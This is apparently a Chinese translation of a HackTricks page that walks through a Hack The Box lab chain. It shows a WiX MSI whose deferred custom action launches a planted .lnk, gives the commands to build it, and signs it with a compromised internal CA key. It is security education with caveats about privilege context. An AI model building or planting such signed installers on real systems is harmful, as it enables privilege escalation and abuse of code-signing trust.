# <span class="translation-source-anchor" id="使用-wix-创建-custom-action-msi"></span><span class="translation-source-anchor" id="creating-a-custom-action-msi-with-wix"></span>使用 WiX 创建自定义操作 MSI

{{#include ../../banners/hacktricks-training.md}}

这个历史上的 Hack The Box 攻击链使用 WiX Toolset v3 构建了一个 MSI，用于启动此前植入的 `.lnk` 文件。**MSI 并不会自动以特权运行**：其执行上下文取决于 Windows Installer 策略、自定义操作属性以及安装它的人。在所引用的场景中，攻击者还窃取了一个受信任的签名 CA，并将签名后的 MSI 放入另一个用户监视的文件夹中。<sup>[[1]](#references)[[3]](#references)</sup>

要全面了解 wix MSI 的用法示例，建议参阅[此页面](https://www.codeproject.com/Tips/105638/A-quick-introduction-Create-an-MSI-installer-with)。在此处，你可以找到各种演示 wix MSI 用法的示例。<sup>[[2]](#references)</sup>

该 MSI 会运行 `C:\Users\Public\Desktop\Shortcuts\rick.lnk`。原始 WiX v3 XML 保留如下：<sup>[[1]](#references)</sup>

```html
<?xml version="1.0"?>
<Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
<Product Id="*" UpgradeCode="12345678-1234-1234-1234-111111111111" Name="Example Product Name"
Version="0.0.1" Manufacturer="@_xpn_" Language="1033">
<Package InstallerVersion="200" Compressed="yes" Comments="Windows Installer Package"/>
<Media Id="1" Cabinet="product.cab" EmbedCab="yes"/>
<Directory Id="TARGETDIR" Name="SourceDir">
<Directory Id="ProgramFilesFolder">
<Directory Id="INSTALLLOCATION" Name="Example">
<Component Id="ApplicationFiles" Guid="12345678-1234-1234-1234-222222222222">
</Component>
</Directory>
</Directory>
</Directory>
<Feature Id="DefaultFeature" Level="1">
<ComponentRef Id="ApplicationFiles"/>
</Feature>
<Property Id="cmdline">cmd.exe /C "c:\users\public\desktop\shortcuts\rick.lnk"</Property>
<CustomAction Id="Stage1" Execute="deferred" Directory="TARGETDIR" ExeCommand='[cmdline]' Return="ignore"
Impersonate="yes"/>
<CustomAction Id="Stage2" Execute="deferred" Script="vbscript" Return="check">
fail_here
</CustomAction>
<InstallExecuteSequence>
<Custom Action="Stage1" After="InstallInitialize"></Custom>
<Custom Action="Stage2" Before="InstallFiles"></Custom>
</InstallExecuteSequence>
</Product>
</Wix>
```

`InstallerVersion` 声明最低 Windows Installer 版本，`Compressed="yes"` 表示该软件包已压缩。`Stage1` 是延迟执行的，但设置了 `Impersonate="yes"`，因此它会使用安装用户的模拟令牌运行；在此场景中，权限的变化来自后来打开 MSI 的特权用户，而不是该属性凭空授予了 SYSTEM 权限。<sup>[[3]](#references)</sup>

使用 `candle.exe` 将源代码编译为 WiX 对象：<sup>[[1]](#references)</sup>

```
candle.exe -out C:\tmp\wix.wixobj C:\tmp\Ethereal\msi.xml
```

使用 `light.exe` 将该对象链接到 MSI 中：<sup>[[1]](#references)</sup>

```
light.exe -out C:\tmp\Ethereal\rick.msi C:\tmp\wix.wixobj
```

### <span class="translation-source-anchor" id="原始链中使用的签名步骤"></span><span class="translation-source-anchor" id="signing-step-used-in-the-original-chain"></span>原始攻击链中使用的签名步骤

目标工作流接受由遭到入侵的内部 CA 签名的软件包。该报告根据恢复的 `MyCA.cer`/`MyCA.pvk` 生成签名证书，创建 PFX，并对 MSI 进行签名：<sup>[[1]](#references)</sup>

```powershell
makecert.exe -n "CN=Ethereal" -pe -cy end `
  -ic C:\tmp\MyCA.cer -iv C:\tmp\MyCA.pvk -sky signature `
  -sv C:\tmp\rick.pvk C:\tmp\rick.cer
pvk2pfx.exe -pvk C:\tmp\rick.pvk -spc C:\tmp\rick.cer -pfx C:\tmp\rick.pfx
signtool.exe sign /f C:\tmp\rick.pfx C:\tmp\Ethereal\rick.msi
```

攻击者随后将已签名的软件包放入 `D:\DEV\MSIs`，并等待特权工作流/用户执行它。调整此技术时，请保留这一前提条件：如果没有提升权限的安装路径、不安全的策略（例如 `AlwaysInstallElevated`），或具有特权的受害者，此软件包只会以当前用户的权限执行。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Hack The Box - Ethereal：创建恶意 MSI 并获取 root 权限 - 0xRick 的博客](https://0xrick.github.io/hack-the-box/ethereal/#Creating-Malicious-msi-and-getting-root)
- [2] [快速入门：使用 WiX 创建 MSI 安装程序 - CodeProject](https://www.codeproject.com/Tips/105638/A-quick-introduction-Create-an-MSI-installer-with) (see also [wixtools](http://wixtoolset.org))
- [3] [Microsoft Learn — 延迟执行自定义操作（`Impersonate`）](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-in-script-execution-options)

{{#include ../../banners/hacktricks-training.md}}
